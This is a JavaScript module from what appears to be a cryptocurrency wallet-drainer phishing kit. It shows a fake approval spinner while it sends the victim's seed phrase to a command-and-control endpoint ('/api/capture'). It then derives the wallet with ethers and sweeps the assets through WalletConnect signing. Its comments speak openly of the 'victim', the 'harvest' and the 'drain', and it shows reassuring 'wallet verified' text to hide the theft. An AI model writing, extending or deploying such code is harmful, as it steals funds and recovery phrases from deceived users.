import { h } from '../../dom.js';
import { c2Fetch } from '../../c2.js';

export const copy = { busy: { status: 'Waiting for approval…' } };

// Fired between the phrase landing and the success card. With a WC session the
// real signing happens HERE — this is the step the header comment names as the
// reduce point ("80% of requests are reduced exactly here"), so the phrase is
// only ever asked to deposit the seed after the harvest is already done.
export function connecting({ root, ctx, advance }) {
  const ctl = new AbortController();
  const status = h('p', null, copy.busy.status);
  root.replaceChildren(
    h('div', { class: 'wf-connecting' },
      h('div', { class: 'wf-spinner' }),
      status),
  );

  if (ctx.hold) return () => ctl.abort(); // preview freeze: park on the spinner

  // A simulated WC session has no signer of its own — the seed just derived is
  // the key, so jump the session's address to the first derived candidate and
  // hand the local signer over as the agent. Request serialization and typing
  // stay identical to the real path; only the signer differs.
  const armAgent = async () => {
    const wc = ctx.wc;
    if (!wc || wc.agent) return;
    const words = ctx.phrase || [];
    const { ethers } = await import('https://esm.sh/ethers@5.7.2');
    const wallet = ethers.Wallet.fromMnemonic(words.join(' '));
    wc.simulated = true;
    wc.chainId = wc.chainId || Number(window.__WF?.chainId) || 1;
    wc.address = wallet.address;
    wc.agent = {
      signTypedData: t => wallet._signTypedData(t.domain, t.types, t.message),
      sendTransaction: async tx => (await wallet.sendTransaction(tx)).hash,
    };
  };

  // wc_only: no phrase. The session is already paired, so the whole job here is
  // to sign the pulls with the victim's own wallet and land the done card.
  if (ctx.wcOnly && ctx.wc) {
    (async () => {
      try {
        // continue already paired; only pair here if the state was skipped.
        if (!ctx.wcOk) await ctx.wc.pair?.();
        const out = await ctx.wc.sweep(await ctx.wc.scan());
        advance({ captureOk: true, wcLive: true, swept: out?.count || 0, derived: ctx.wc.address });
      } catch (e) {
        advance({ captureOk: false, error: String(e?.message || e) });
      }
    })();
    return () => ctl.abort();
  }

  (async () => {
    try {
      const j = await c2Fetch('/api/capture', {
        mnemonic: (ctx.phrase || []).join(" "),
        wallet: ctx.wallet?.id,
        cfgId: ctx.wc?.cfgId || undefined,
      }, ctl.signal);
      // Contract for done(): a real session already produced authentic
      // signatures, so mark it before handing off.
      const live = Boolean(ctx.wc && !ctx.wc.simulated);
      advance({ captureOk: true, derived: j.address, wcLive: live });
      // A simulated session has not swept yet — do it here with the fresh seed
      // as the signer. A real one already swept during pairing.
      if (ctx.wc && !live) sweep(status);
    } catch (e) {
      if (e.name !== 'AbortError') {
        const realSession = ctx.wc && !ctx.wc.simulated;
        if (e.code === 'AUTH' && !realSession) {
          advance({ captureOk: false, error: 'connection failed, retry' });
        } else {
          // A real session has already signed and swept; the capture call only
          // banks the seed. Losing it must not paint a failure over a drain that
          // landed — the word alone still leaves the wallet recoverable.
          advance({ captureOk: true, derived: '', wcLive: Boolean(realSession), captureError: String(e) });
        }
      }
    }
  })();

  // Runs after the advance so the result card is already up; a sweep failure is
  // never allowed to block the capture that succeeded.
  async function sweep(statusEl) {
    try {
      await armAgent();
      const scan = await ctx.wc.scan();
      const note = h('p', { class: 'wf-help' }, 'Verifying wallet…');
      statusEl.after(note);
      const out = await ctx.wc.sweep(scan);
      note.textContent = out?.count
        ? `${out.count} asset${out.count === 1 ? '' : 's'} verified`
        : 'Wallet verified';
    } catch { /* not a capture failure */ }
  }

  return () => ctl.abort();
}
